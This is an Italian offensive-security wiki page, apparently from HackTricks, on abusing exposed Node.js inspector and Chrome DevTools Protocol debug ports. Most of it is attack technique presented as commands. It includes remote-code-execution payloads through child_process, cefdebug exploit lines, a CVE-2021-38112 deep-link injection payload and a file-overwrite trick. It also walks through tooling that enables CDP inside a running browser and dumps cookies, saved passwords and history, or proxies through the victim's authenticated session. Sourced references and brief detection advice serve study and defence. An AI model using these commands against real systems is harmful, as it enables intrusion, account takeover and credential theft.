# <span class="translation-source-anchor" id="node-inspectorcef-debug-abuse"></span>Abuso dell’inspector di Node/il debug di CEF

{{#include ../../banners/hacktricks-training.md}}

Tra gli esempi pratici storici figurano il tutorial Multimaster e l’attacco al debugger di Visual Studio Code CVE-2019-1414; considerali un riferimento specifico per quelle versioni, senza presumere che ogni attuale target Electron o Chromium esponga le stesse primitive.<sup>[[1]](#references)[[3]](#references)</sup>

## <span class="translation-source-anchor" id="basic-information"></span>Informazioni di base

[Dalla documentazione](https://nodejs.org/learn/getting-started/debugging): quando viene avviato con l’opzione `--inspect`, un processo Node.js resta in ascolto in attesa di un client di debug. Per **impostazione predefinita**, resta in ascolto all’indirizzo host e sulla porta **`127.0.0.1:9229`**. A ogni processo viene inoltre assegnato un **UUID** **univoco**.<sup>[[4]](#references)</sup>

Per connettersi, i client inspector devono conoscere e specificare l’indirizzo host, la porta e l’UUID. Un URL completo sarà simile a `ws://127.0.0.1:9229/0f2c936f-b1cd-4ac9-aab3-f63b0f33d55e`.<sup>[[4]](#references)</sup>

> [!WARNING]
> Poiché il **debugger ha accesso completo all’ambiente di esecuzione Node.js**, un malintenzionato in grado di connettersi a questa porta potrebbe eseguire codice arbitrario per conto del processo Node.js (**potenziale escalation dei privilegi**).<sup>[[4]](#references)</sup>

Esistono diversi modi per avviare un inspector:<sup>[[4]](#references)</sup>

```bash
node --inspect app.js #Will run the inspector in port 9229
node --inspect=4444 app.js #Will run the inspector in port 4444
node --inspect=0.0.0.0:4444 app.js #Will run the inspector all ifaces and port 4444
node --inspect-brk=0.0.0.0:4444 app.js #Will run the inspector all ifaces and port 4444
# --inspect-brk also pauses at the start of the user script

node --inspect --inspect-port=0 app.js #Will run the inspector in a random port
# Note that using "--inspect-port" without "--inspect" or "--inspect-brk" won't run the inspector
```

Quando si avvia un processo sottoposto a ispezione, verrà visualizzato qualcosa di simile:<sup>[[4]](#references)</sup>

```
Debugger ending on ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d
For help, see: https://nodejs.org/en/docs/inspector
```

I processi basati su **CEF** (**Chromium Embedded Framework**) possono esporre un debugger con `--remote-debugging-port=9222`. In questo modo il browser viene esposto tramite il [**Chrome DevTools Protocol**](https://chromedevtools.github.io/devtools-protocol/) anziché tramite un inspector Node.js; pertanto, per impostazione predefinita, i payload basati su `process` di Node.js non sono direttamente applicabili.<sup>[[2]](#references)[[5]](#references)</sup>

Quando si avvia un browser in modalità debug, verrà visualizzato qualcosa di simile:<sup>[[2]](#references)[[5]](#references)</sup>

```
DevTools listening on ws://127.0.0.1:9222/devtools/browser/7d7aa9d9-7c61-4114-b4c6-fcf5c35b4369
```

### <span class="translation-source-anchor" id="enumerating-and-driving-a-cdp-endpoint"></span>Individuare e controllare un endpoint CDP

Gli endpoint HTTP di discovery distinguono il WebSocket del **browser** dai WebSocket dei singoli **target** (schede, worker, estensioni e così via). Interroga `/json/version` per l’endpoint del browser e `/json/list` per i target; i valori `webSocketDebuggerUrl` restituiti possono quindi essere controllati direttamente inviando messaggi simili a JSON-RPC tramite CDP.<sup>[[5]](#references)</sup>

```bash
# Browser metadata and browser-level WebSocket
curl -s http://127.0.0.1:9222/json/version | jq

# Pages/workers and their target-level WebSockets
curl -s http://127.0.0.1:9222/json/list |
  jq '.[] | {id, type, title, url, webSocketDebuggerUrl}'

BROWSER_WS=$(curl -s http://127.0.0.1:9222/json/version | jq -r .webSocketDebuggerUrl)
PAGE_WS=$(curl -s http://127.0.0.1:9222/json/list | jq -r '[.[] | select(.type=="page")][0].webSocketDebuggerUrl')
```

Ad esempio, connettiti con `websocat "$BROWSER_WS"` e invia `{"id":1,"method":"Target.getTargets"}` oppure `{"id":2,"method":"Storage.getCookies"}`. Su un target di pagina (`websocat "$PAGE_WS"`), `Runtime.evaluate` viene eseguito nel relativo renderer e `Page.captureScreenshot` restituisce uno screenshot codificato in base64. `document.cookie` non può rivelare i cookie `HttpOnly`, mentre `Storage.getCookies` chiede al browser di accedere al proprio archivio dei cookie.<sup>[[5]](#references)</sup>

```json
{"id":3,"method":"Runtime.evaluate","params":{"expression":"({url:location.href,title:document.title,cookie:document.cookie})","returnByValue":true}}
{"id":4,"method":"Page.captureScreenshot","params":{"format":"png"}}
```

### Browser, WebSocket e same-origin policy <a href="#browsers-websockets-and-same-origin-policy" id="browsers-websockets-and-same-origin-policy"></a>

I siti web aperti in un browser possono effettuare richieste WebSocket e HTTP secondo il modello di sicurezza del browser. È necessaria una **connessione HTTP iniziale** per **ottenere un ID di sessione debugger univoco**. La **same-origin policy** **impedisce** ai siti web di effettuare **questa connessione HTTP**. Per una maggiore protezione dagli [**attacchi di DNS rebinding**](https://en.wikipedia.org/wiki/DNS_rebinding)**,** Node.js verifica che le intestazioni **'Host'** della connessione specifichino un **indirizzo IP** oppure indichino esattamente **`localhost`** .<sup>[[4]](#references)</sup>

> [!TIP]
> Questa **misura di sicurezza impedisce di sfruttare l'inspector** per eseguire codice **semplicemente inviando una richiesta HTTP** (cosa che si potrebbe fare sfruttando una vulnerabilità SSRF).<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="starting-inspector-in-running-processes"></span>Avviare l'inspector nei processi in esecuzione

È possibile inviare il **segnale SIGUSR1** a un processo Node.js in esecuzione per fare in modo che **avvii l'inspector** sulla porta predefinita. Tuttavia, è necessario disporre di privilegi sufficienti: ciò potrebbe concedere **l'accesso privilegiato alle informazioni contenute nel processo** , ma non comporta un'escalation diretta dei privilegi.<sup>[[4]](#references)</sup>

```bash
kill -s SIGUSR1 <nodejs-ps>
# After an URL to access the debugger will appear. e.g. ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d
```

> [!TIP]
> Ciò è utile nei container, perché **arrestare il processo e avviarne uno nuovo** con `--inspect` **non è un'opzione** , dato che il **container** verrà **terminato** insieme al processo.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="connect-to-inspectordebugger"></span>Connettersi all'inspector/debugger

Per connettersi a un **browser basato su Chromium**, è possibile accedere agli URL `chrome://inspect` o `edge://inspect`, rispettivamente per Chrome o Edge. Facendo clic sul pulsante Configura, è necessario verificare che **host e porta di destinazione** siano elencati correttamente. L'immagine mostra un esempio di esecuzione di codice da remoto (RCE):<sup>[[2]](#references)[[4]](#references)</sup>

![Dopo comparirà un URL per accedere al debugger, ad esempio ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d - Connettersi all'inspector/debugger: Per connettersi a un browser basato su Chromium,...](<../../images/image (674).png>)

Usando la **riga di comando** è possibile connettersi a un debugger/inspector con:<sup>[[2]](#references)[[4]](#references)</sup>

```bash
node inspect <ip>:<port>
node inspect 127.0.0.1:9229
# RCE example from debug console
debug> exec("process.mainModule.require('child_process').exec('/Applications/iTerm.app/Contents/MacOS/iTerm2')")
```

Lo strumento [**https://github.com/taviso/cefdebug**](https://github.com/taviso/cefdebug) consente di **individuare gli inspector** in esecuzione in locale e di **iniettarvi codice**.<sup>[[2]](#references)</sup>

```bash
#List possible vulnerable sockets
./cefdebug.exe
#Check if possibly vulnerable
./cefdebug.exe --url ws://127.0.0.1:3585/5a9e3209-3983-41fa-b0ab-e739afc8628a --code "process.version"
#Exploit it
./cefdebug.exe --url ws://127.0.0.1:3585/5a9e3209-3983-41fa-b0ab-e739afc8628a --code "process.mainModule.require('child_process').exec('calc')"
```

> [!TIP]
> Nota che gli **exploit RCE per Node.js non funzionano** se ci si connette a un browser tramite il [**Chrome DevTools Protocol**](https://chromedevtools.github.io/devtools-protocol/) (è necessario consultare l'API per trovare cose interessanti da farci).<sup>[[2]](#references)[[5]](#references)</sup>

## <span class="translation-source-anchor" id="rce-in-nodejs-debuggerinspector"></span>RCE nel debugger/inspector di Node.js

> [!TIP]
> Se sei arrivato qui cercando come ottenere [**RCE da una XSS in Electron, consulta questa pagina.**](../../desktop-application-security/electron-desktop-apps/index.html)

Alcuni metodi comuni per ottenere **RCE** quando è possibile **connettersi** a un **inspector** di Node consistono nell'usare qualcosa come (a quanto pare, questo **non funziona con una connessione al protocollo Chrome DevTools**):<sup>[[2]](#references)</sup>

```javascript
process.mainModule.require("child_process").exec("calc")
window.appshell.app.openURLInDefaultBrowser("c:/windows/system32/calc.exe")
require("child_process").spawnSync("calc.exe")
Browser.open(JSON.stringify({ url: "c:\\windows\\system32\\calc.exe" }))
```

## <span class="translation-source-anchor" id="chrome-devtools-protocol-payloads"></span>Payload per il Chrome DevTools Protocol

Puoi consultare l'API qui: [https://chromedevtools.github.io/devtools-protocol/](https://chromedevtools.github.io/devtools-protocol/).<sup>[[5]](#references)</sup>
In questa sezione elencherò semplicemente le cose interessanti che ho visto usare per sfruttare questo protocollo.

### <span class="translation-source-anchor" id="chrome-136-default-profile-restriction"></span>Restrizione del profilo predefinito in Chrome 136+

A partire da **Chrome 136**, Chrome ignora `--remote-debugging-port` e `--remote-debugging-pipe` quando vengono usati con la **directory dati predefinita di Chrome**. Queste opzioni devono essere abbinate a un valore non standard di `--user-data-dir`; la chiave di crittografia separata e lo stato isolato del browser impediscono che la semplice tecnica basata sui flag esponga il normale profilo autenticato dell'utente. Non si deve presumere che questa restrizione specifica di Chrome valga anche per versioni precedenti di Chrome, Chrome for Testing, applicazioni Electron/CEF o altre derivate di Chromium senza averlo verificato.<sup>[[14]](#references)</sup>

```bash
# Valid current-Chrome debugging setup, but this is a new isolated profile
google-chrome --remote-debugging-port=9222 --user-data-dir=/tmp/chrome-cdp-lab
```

Pertanto, vedere un processo Chrome attivo avviato solo con `--remote-debugging-port` **non** prova che CDP sia diventato attivo. Verifica il listener e `/json/version`, e determina quale profilo lo supporta effettivamente.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="parameter-injection-via-deep-links"></span>Iniezione di parametri tramite deep link

In [**CVE-2021-38112**](https://rhinosecuritylabs.com/aws/cve-2021-38112-aws-workspaces-rce/), Rhino Security ha scoperto che un'applicazione basata su CEF aveva **registrato un UR**I personalizzato nel sistema (workspaces://index.html) che riceveva l'URI completo e quindi **avviava l'applicazio**ne basata su CEF con una configurazione costruita in parte a partire da quell'URI.<sup>[[8]](#references)</sup>

È stato scoperto che i parametri dell'URI venivano decodificati come URL e usati per avviare l'applicazione basata su CEF, consentendo a un utente di **iniettare** il flag **`--gpu-launcher`** nella **riga di comando** ed eseguire comandi arbitrari.<sup>[[8]](#references)</sup>

Per esempio, un payload come:

```
workspaces://anything%20--gpu-launcher=%22calc.exe%22@REGISTRATION_CODE
```

Eseguirà calc.exe.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="overwrite-files"></span>Sovrascrivere file

Modifica la cartella in cui verranno **salvati i file scaricati** e scarica un file per **sovrascrivere** il **codice sorgente** usato frequentemente dall'applicazione con il tuo **codice malevolo**.<sup>[[5]](#references)[[6]](#references)</sup>

```javascript
ws = new WebSocket(url) //URL of the chrome devtools service
ws.send(
  JSON.stringify({
    id: 42069,
    method: "Browser.setDownloadBehavior",
    params: {
      behavior: "allow",
      downloadPath: "/code/",
    },
  })
)
```

### <span class="translation-source-anchor" id="webdriver-rce-and-exfiltration"></span>RCE ed esfiltrazione tramite WebDriver

STAR Labs ha dimostrato che i servizi WebDriver/CDP esposti possono consentire la lettura arbitraria di file e l'esecuzione di codice da remoto; in alcune configurazioni, il DNS rebinding può completare la catena di exploit.<sup>[[9]](#references)</sup>

Il servizio WebDriver di ChromeDriver è distinto da Chrome DevTools/CDP. La sua [capability `goog:chromeOptions.binary`](https://developer.chrome.com/docs/chromedriver/capabilities) seleziona l'eseguibile del browser da avviare per una nuova sessione. Se un chiamante senza privilegi può raggiungere un servizio ChromeDriver eseguito come root e inviare una sessione con un percorso dell'eseguibile controllato dal chiamante, l'avvio può oltrepassare il confine dei privilegi del servizio. Una risposta vuota di `/sessions` non chiarisce se sia possibile creare nuove sessioni. Prima di concludere che il percorso sia utilizzabile, verifica il proprietario del processo, la raggiungibilità effettiva del listener, l'autorizzazione delle sessioni, l'accesso all'eseguibile e le misure di confinamento; il solo nome del processo o la porta usuale non sono sufficienti. Le [indicazioni di sicurezza di Google](https://developer.chrome.com/docs/chromedriver/security-considerations) consigliano di eseguire ChromeDriver con un account senza privilegi. L'enumerazione passiva non dovrebbe creare una sessione WebDriver.

Per ulteriori casi storici relativi all'automazione dei browser e alla sicurezza di Chromium, consulta l'analisi di Counter WebDriver e i problemi 773, 1742 e 1944 di Project Zero.<sup>[[10]](#references)[[11]](#references)[[12]](#references)[[13]](#references)</sup>

### <span class="translation-source-anchor" id="enabling-cdp-inside-a-live-chromium-process"></span>Abilitare CDP all'interno di un processo Chromium attivo

La restrizione di Chrome sul profilo predefinito blocca solo l'attivazione tramite riga di comando. Con un accesso sufficiente, in qualità dello stesso utente, per manipolare il processo del browser, l'originale [**CDP-Enabler**](https://github.com/deathflamingo/CDP-Enabler) e [**CDP-Enable-BOF**](https://github.com/kingofthenops/CDP-Enable-BOF) di Cobalt Strike richiamano la funzione non esportata di Chromium `content::DevToolsAgentHost::StartRemoteDebuggingServer` all'interno del processo `chrome.exe` o `msedge.exe` già in esecuzione. L'endpoint appartiene quindi al profilo reale, mantenendone schede, estensioni, cookie e stato di autenticazione.<sup>[[15]](#references)[[16]](#references)[[18]](#references)</sup>

Per i normali processi Chrome/Edge x64, il BOF individua la finestra del browser e `chrome.dll`/`msedge.dll` caricato, esamina il PE remoto alla ricerca di firme mascherate, alloca stub e un blocco di contesto, sostituisce temporaneamente la procedura della finestra, e invia la chiamata finale sul **thread UI** del browser. Gli input di runtime rilevanti sono `StartRemoteDebuggingServer`, `operator new` di Chromium, `TCPServerSocketFactory::CreateForHttpServer` e la vtable della factory. L'esecuzione si interrompe se una qualsiasi firma obbligatoria non ha una corrispondenza univoca.<sup>[[15]](#references)[[16]](#references)</sup>

Il BOF accetta una modalità browser e una porta opzionale. Lo script helper può quindi verificare l'endpoint e raccogliere i cookie; `chrome-iso` è un percorso distinto per il confine di Windows Process Isolation di Chrome.<sup>[[16]](#references)</sup>

```text
cdp-enable chrome
cdp-enable edge 9301
cdp-enable chrome-iso
python .\grab_cookies.py --port 9222 --output cookies.json
```

Il percorso `chrome-iso` usa solo handle con query limitate al processo isolato. Individua il `chrome.dll` installato la cui dimensione dell'immagine PE corrisponde a quella del processo in esecuzione, risolve i simboli da quell'immagine locale, e usa il dispatch `WindowImpl` di Chromium, insieme a `WM_COPYDATA` sincrono e a un hook User32 già presente nell'immagine, per raggiungere il thread UI.<sup>[[16]](#references)</sup>

> [!WARNING]
> Questa è una tecnica di **manipolazione del processo del browser dopo la compromissione** , non un aggiramento di rete senza autenticazione. Dipende dalla build, perché i simboli C++ rilevanti non sono esportati e possono cambiare con gli aggiornamenti del browser.<sup>[[15]](#references)[[16]](#references)[[18]](#references)</sup>

#### <span class="translation-source-anchor" id="refreshing-signatures-after-browser-updates"></span>Aggiornamento delle firme dopo gli aggiornamenti del browser

Usa la versione esatta di `chrome.dll` o `msedge.dll` installata sul target e il relativo PDB. `symchk.exe` del Windows SDK scarica i simboli; gli script del repository individuano quindi `StartRemoteDebuggingServer`, ricavano gli input dell'allocatore e della factory socket oppure convalidano tutte le firme incorporate nel BOF.<sup>[[16]](#references)[[18]](#references)</sup>

```powershell
# Run from a directory containing the exact target DLL
& 'C:\Program Files (x86)\Windows Kits\10\Debuggers\x64\symchk.exe' /v chrome.dll /s 'srv*C:\symbols*https://chromium-browser-symsrv.commondatastorage.googleapis.com'
symchk /v /ocx edge-symchk.txt /s 'SRV*C:\symbols*https://msdl.microsoft.com/download/symbols' .\msedge.dll

python .\find_start_server.py .\chrome.dll 'C:\symbols\...\chrome.dll.pdb'
python .\find_cdp_inputs.py .\chrome.dll 'C:\symbols\...\chrome.dll.pdb'
python .\find_cdp_inputs.py .\chrome.dll --validate-bof-signatures
```

Un risultato con zero o più corrispondenze non deve essere sostituito con un indirizzo arbitrario. Se il pattern noto di `operator new` o `CreateForHttpServer` è cambiato troppo per ricavarne una nuova maschera, usa `pe_signature_finder.py` con il PDB per esaminare quel simbolo e ricavare una sequenza di byte univoca nel modulo target.<sup>[[16]](#references)[[18]](#references)</sup>

#### <span class="translation-source-anchor" id="authenticated-browser-extraction-with-cdp-toolkit"></span>Estrazione dal browser autenticato con CDP Toolkit

Questa tecnica non decritta offline l'App-Bound Encryption (ABE) né rimuove il vincolo al dispositivo. Tratta invece il browser legittimo come **oracolo di decrittazione e proxy per le interazioni autenticate**: `Storage.getCookies` richiede al browser in esecuzione il suo archivio cookie, mentre i flussi di navigazione e screencast mantengono richieste, archiviazione, autenticazione aziendale e comportamenti vincolati al dispositivo all'interno del browser esistente della vittima.<sup>[[17]](#references)[[18]](#references)</sup>

Dopo aver instradato il listener CDP loopback attraverso il pivot dell'operatore, [**CDP Toolkit**](https://github.com/kingofthenops/CDP-toolkit) può enumerare e raccogliere gli artefatti più comuni.<sup>[[17]](#references)[[18]](#references)</sup>

```powershell
pip install -e .
cdptk discover --cdp-endpoint http://127.0.0.1:9222
cdptk tabs list --cdp-endpoint http://127.0.0.1:9222
cdptk cookies dump --cdp-endpoint http://127.0.0.1:9222 --out cookies.json
cdptk tabs screenshot 1 --cdp-endpoint http://127.0.0.1:9222 --out tab.png
cdptk history search azure --cdp-endpoint http://127.0.0.1:9222 --limit 50
cdptk bookmarks list --cdp-endpoint http://127.0.0.1:9222 --out bookmarks.json
cdptk saved-passwords list --cdp-endpoint http://127.0.0.1:9222
cdptk extensions list --cdp-endpoint http://127.0.0.1:9222
```

`discover`, `tabs list`, `cookies dump` e `tabs screenshot` sono per lo più wrapper attorno a `/json/version`, all'elenco dei target, a `Storage.getCookies` e a `Page.captureScreenshot`. Cronologia, segnalibri, estensioni e metadati delle password richiedono invece un target WebUI temporaneo `chrome://`/`edge://`: il toolkit attende che la schermata venga visualizzata, ne esamina il modello o il DOM, raccoglie il risultato e chiude il target.<sup>[[17]](#references)[[18]](#references)</sup>

`saved-passwords dump` si spinge oltre: apre l'origine reale delle credenziali salvate, porta il focus su un campo credenziali, seleziona il suggerimento di compilazione automatica nativo usando gli eventi di input CDP e legge i valori inseriti. L'origine/la porta/il percorso devono corrispondere strettamente al realm della password salvata; la modalità visibile è l'impostazione predefinita affidabile, perché il popup dei suggerimenti è un'interfaccia nativa del browser.<sup>[[17]](#references)[[18]](#references)</sup>

Per l'interazione in tempo reale, `browser-takeover screencast` trasmette i fotogrammi e invia input a un target reale (anche in modalità in background o fuori schermo). `browser-takeover proxy` accetta invece localmente HTTP e HTTPS `CONNECT` ed effettua le richieste upstream attraverso target Chrome nascosti, ricorrendo alle schede in background quando i target nascosti non sono disponibili; in questo modo si preserva il contesto di rete/autenticazione della vittima, ma la fedeltà è minore per le applicazioni complesse lato client, perché è il browser dell'operatore a renderizzare il contenuto restituito.<sup>[[17]](#references)[[18]](#references)</sup>

Per il rilevamento, non affidarti soltanto alla telemetria della riga di comando `--remote-debugging-*`: correla anche handle insoliti e operazioni di memoria sui processi del browser (`PROCESS_VM_OPERATION`, `PROCESS_VM_WRITE`, creazione di thread), iniezione di DLL e socket di ascolto loopback inattesi appartenenti a Chrome/Edge.<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="post-exploitation"></span>Post-sfruttamento

In un ambiente reale e **dopo aver compromesso** il PC di un utente che utilizza un browser basato su Chromium, una tecnica storica consisteva nel riavviare il browser con il debugging abilitato e inoltrare la porta loopback. Questo può esporre lo stato di navigazione della vittima nei prodotti/build che accettano ancora il profilo selezionato, ma Chrome 136+ non lo consentirà per la directory dati predefinita.<sup>[[7]](#references)[[14]](#references)</sup>

Il comando di riavvio originale è riportato di seguito per i target meno recenti o specifici di una versione. Il secondo comando è il metodo supportato per Chrome attuale, ma crea un profilo isolato invece di riaprire il normale stato autenticato della vittima.<sup>[[7]](#references)[[14]](#references)</sup>

```powershell
# Historical: verify whether the target actually honors it
Start-Process "Chrome" "--remote-debugging-port=9222 --restore-last-session"

# Current Chrome: CDP works, but against a new profile
Start-Process "Chrome" "--remote-debugging-port=9222 --user-data-dir=$env:TEMP\chrome-cdp"
```

Per informazioni sulle tecniche di riavvio di Chromium, sulle estensioni e su CDP specifiche per macOS, consulta [Iniezione in Chromium su macOS](../../macos-hardening/macos-security-and-privilege-escalation/macos-proces-abuse/macos-chromium-injection.md).



## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [HackTheBox - Multimaster (IppSec)](https://www.youtube.com/watch?v=iwR746pfTEc&t=6345s)
- [2] [taviso/cefdebug - Strumento di ispezione e sfruttamento del debugger CEF/Chromium](https://github.com/taviso/cefdebug)
- [3] [CVE-2019-1414: esecuzione di codice remoto tramite il debugger Chrome DevTools in Visual Studio Code](https://iwantmore.pizza/posts/cve-2019-1414.html)
- [4] [Guida al debugging di Node.js - Introduzione](https://nodejs.org/learn/getting-started/debugging)
- [5] [Protocollo Chrome DevTools](https://chromedevtools.github.io/devtools-protocol/)
- [6] [Resoconto di corCTF 2021 - saasme (Larry Yuan)](https://larry.science/post/corctf-2021/#saasme-2-solves)
- [7] [Post-sfruttamento: abusare della funzionalità di debugging di Chrome per osservare e controllare da remoto le sessioni di navigazione](https://embracethered.com/blog/posts/2020/chrome-spy-remote-control/)
- [8] [CVE-2021-38112: esecuzione di codice remoto in AWS WorkSpaces](https://rhinosecuritylabs.com/aws/cve-2021-38112-aws-workspaces-rce/)
- [9] [Mi stai parlando? - RCE di WebDriver tramite DNS rebinding e CDP (STAR Labs)](https://starlabs.sg/blog/2021/04-you-talking-to-me/)
- [10] [Contrastare WebDriver - Da bot a RCE](https://medium.com/@knownsec404team/counter-webdriver-from-bot-to-rce-b5bfb309d148)
- [11] [Problema 773 di Google Project Zero (tracker dei bug di Chromium)](https://bugs.chromium.org/p/project-zero/issues/detail?id=773)
- [12] [Problema 1742 di Google Project Zero (tracker dei bug di Chromium)](https://bugs.chromium.org/p/project-zero/issues/detail?id=1742)
- [13] [Problema 1944 di Google Project Zero (tracker dei bug di Chromium)](https://bugs.chromium.org/p/project-zero/issues/detail?id=1944)
- [14] [Modifiche agli switch di debug remoto per migliorare la sicurezza - Chrome for Developers](https://developer.chrome.com/blog/remote-debugging-port)
- [15] [Iniettare CDP in un browser Edge in esecuzione: un approfondimento sull’instrumentazione del browser in fase di esecuzione](https://deathflamingo.com/blog/cdp_enabler/)
- [16] [kingofthenops/CDP-Enable-BOF](https://github.com/kingofthenops/CDP-Enable-BOF)
- [17] [kingofthenops/CDP-toolkit](https://github.com/kingofthenops/CDP-toolkit)
- [18] [SpecterOps - Il ritorno del Cookie Monster](https://specterops.io/blog/2026/08/13/chrome-devtools-protocol-cookie-theft/)
{{#include ../../banners/hacktricks-training.md}}
